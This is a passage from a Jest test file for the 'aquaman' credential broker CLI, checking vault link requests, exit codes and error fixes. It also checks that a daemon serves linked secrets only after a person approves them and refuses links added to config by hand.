      const r = await run(['request', REF, '--from', ITEM, '--env', 'GITHUB_TOKEN', '--json']);
      expect(r.code).toBe(0);
      expect(JSON.parse(r.stdout)).toEqual({ status: 'linked', ref: REF, env: 'GITHUB_TOKEN' });
      expect(parseYaml(fs.readFileSync(path.join(sb.config, 'projects.yaml'), 'utf-8')).projects.app.env).toEqual({ GITHUB_TOKEN: REF });
    }, T * 2);

    it.each([
      ['another backend\'s scheme', 'bw://GitHub/password', 'link_backend_mismatch', vaultEnv],
      ['a locator that does not parse', 'vault://secret/-x#y', 'link_invalid_locator', vaultEnv],
      ['a backend that takes no links', ITEM, 'link_unsupported_backend', () => ({})],
    ])('%s is a wrong command: exit 1 with the code and a fix, and the daemon is never asked', async (_name, locator, code, env) => {
      await answer(200, { status: 'linked', ref: REF });
      const r = await run(['request', REF, '--from', locator, '--json'], env());
      expect(r.code).toBe(1);
      const out = JSON.parse(r.stdout);
      expect(out).toMatchObject({ status: 'error', ref: REF, code });
      expect(out.fix).toBeTruthy();
      expect(proxy!.requests).toEqual([]);
    }, T);

    it.each([
      [404, { error: 'Nothing could be read at the locator', fix: 'Check the item and field names', code: 'link_unreadable' }],
      [404, { error: 'already has a value stored by aquaman', fix: 'aquaman credentials delete github token', code: 'link_value_stored' }],
      [409, { error: 'github/token is already linked to another item', fix: 'aquaman credentials unlink github/token', code: 'link_exists' }],
    ])('a refusal by the daemon (%i %o) is exit 4 with its code and fix', async (status, body) => {
      await answer(status, body);
      const r = await run(['request', REF, '--from', ITEM, '--json']);
      expect(r.code).toBe(4);
      expect(JSON.parse(r.stdout)).toEqual({ status: 'error', ref: REF, error: body.error, code: body.code, fix: body.fix });
    }, T);

    it('declined is exit 2 with no fix, pending is exit 3 with the by-hand command', async () => {
      await answer(200, { status: 'declined', ref: REF, reason: 'the person at the dialog said no' });
      const declined = await run(['request', REF, '--from', ITEM, '--json']);
      expect(declined.code).toBe(2);
      expect(JSON.parse(declined.stdout).fix).toBeUndefined();
      await proxy!.close();

      const manual = `aquaman credentials link github/token '${ITEM}' && aquaman broker allow ${REF}`;
      await answer(200, { status: 'pending', ref: REF, reason: 'nobody answered the dialog', fix: manual });
      const pending = await run(['request', REF, '--from', ITEM, '--json']);
      expect(pending.code).toBe(3);
      expect(JSON.parse(pending.stdout).fix).toBe(manual);
    }, T * 2);

    it('the help lists the option, the status and its exit code', async () => {
      const r = await run(['request', '--help']);
      expect(r.stdout).toContain('--from <locator>');
      expect(r.stdout).toMatch(/linked\s+0\s+--from named an existing vault item/);
      const link = await run(['credentials', 'link', '--help']);
      expect(link.stdout).toContain('vault://<mount>/<path>#<field>');
      expect(link.stdout).toContain('aquaman request <ref> --from <locator>');
    }, T * 2);
  });

  describe('a running daemon', () => {
    const get = () => run(['get', REF]);

    /**
     * What the daemon does once a person allowed a link in its dialog, done
     * here with a store of the test's own over the same vault and config.yaml:
     * the item is read, the approval recorded, the link written.
     */
    async function approveAsThePersonDid(): Promise<void> {
      const store = await createCredentialStore({ backend: 'vault', vaultAddress: vaultAddr, vaultToken: 'hvs.links-cli-test', links: 'always', linksConfigPath: configFile() });
      const made = await createCredentialLinker({ store, backend: 'vault', configPath: configFile() }).establish('github', 'token', ITEM);
      expect(made).toEqual({ ok: true });
    }

    /** The person's approval for the reference being handed out, written to the vault as the daemon writes it. */
    async function approveRefAsThePersonDid(): Promise<void> {
      const was = vault.acceptWrites;
      vault.acceptWrites = true;
      const store = await createCredentialStore({ backend: 'vault', vaultAddress: vaultAddr, vaultToken: 'hvs.links-cli-test' });
      await approveRefs(store, 'github/token');
      vault.acceptWrites = was;
    }

    it('serves a link approved after it started, stops when the link is removed, does not serve it written back by hand, and never changes the item', async () => {
      vault.acceptWrites = true;
      // A cache TTL, so that a value read through the link would outlive it if nothing dropped it.
      sb.writeConfig('credentials:\n  backend: vault\n  cacheTtlSeconds: 900\n');
      await approveRefAsThePersonDid();
      await startDaemon(sb, { env: vaultEnv() });
      expect((await run(['broker', 'allow', REF])).code).toBe(0);

      const before = await get();
      expect(before.code).toBe(1);
      expect(before.stderr).toContain('No credential found for github/token');

      await approveAsThePersonDid();
      const value = await get();
      expect(value.code, value.stderr).toBe(0);
      expect(value.stdout).toBe(ITEM_VALUE);
      // Read again: served from the daemon's cache this time.
      const reads = () => seen.filter((r) => r.url === '/v1/secret/data/apps/github').length;
      const readsSoFar = reads();
      expect((await get()).stdout).toBe(ITEM_VALUE);
      expect(reads()).toBe(readsSoFar);

      expect((await run(['credentials', 'unlink', 'github/token'])).code).toBe(0);
      expect(approvalInVault()).toEqual({ v: 1, links: {} });
      const after = await get();
      expect(after.code).toBe(1);
      expect(after.stdout).not.toContain(ITEM_VALUE);
      expect(after.stderr).toContain('No credential found for github/token');

      // The same link, put back into config.yaml with no person asked: the daemon reads nothing.
      const raw = parseYaml(fs.readFileSync(configFile(), 'utf-8'));
      raw.credentials.links = { 'github/token': ITEM };
      fs.writeFileSync(configFile(), stringifyYaml(raw), { mode: 0o600 });
      const byHand = await get();
      expect(byHand.code).toBe(1);
      expect(byHand.stdout).toBe('');
      expect(byHand.stderr).toContain('no approval for that link is recorded in the vault, so the item is not read');
      expect(reads()).toBe(readsSoFar);

      // Both changes are in the audit log, next to the reads they explain.
      const tail = await run(['audit', 'tail']);
      expect(tail.stdout).toContain(`link set: github/token is read from ${ITEM}`);
      expect(tail.stdout).toContain('link removed: github/token');

      // Everything written to the vault is under aquaman's own reserved service; the item was only read.
      expect(writes().filter((w) => !w.url.startsWith('/v1/secret/data/aquaman/aquaman_internal/'))).toEqual([]);
      expect(itemRequests().every((r) => r.method === 'GET')).toBe(true);
    }, T * 5);

    it('a link and a declaration written into config.yaml by hand hand out nothing: the item is never read', async () => {
      sb.writeConfig(`credentials:\n  backend: vault\n  links:\n    github/token: ${ITEM}\nbroker:\n  allowedRefs:\n    - ${REF}\n`);
      // The reference itself is approved, so what is left to refuse on is the link.
      await approveRefAsThePersonDid();
      await startDaemon(sb, { env: vaultEnv() });
      const r = await get();
      expect(r.code).toBe(1);
      expect(r.stdout).toBe('');
      expect(r.stderr).not.toContain(ITEM_VALUE);
      expect(r.stderr).toContain('no approval for that link is recorded in the vault, so the item is not read');
      expect(r.stderr).toContain(`aquaman credentials link github/token '${ITEM}'`);
      expect(seen.map((s) => s.url)).not.toContain('/v1/secret/data/apps/github');
    }, T * 2);

    it('does not hand out a linked reference that is not declared', async () => {
      sb.writeConfig(`credentials:\n  backend: vault\n  links:\n    github/token: ${ITEM}\n`);
      await startDaemon(sb, { env: vaultEnv() });
      const r = await get();
      expect(r.code).toBe(1);
      expect(r.stderr).toContain('not declared');
      expect(r.stdout).toBe('');
      expect(seen.map((s) => s.url)).not.toContain('/v1/secret/data/apps/github');
    }, T * 2);
  });
});
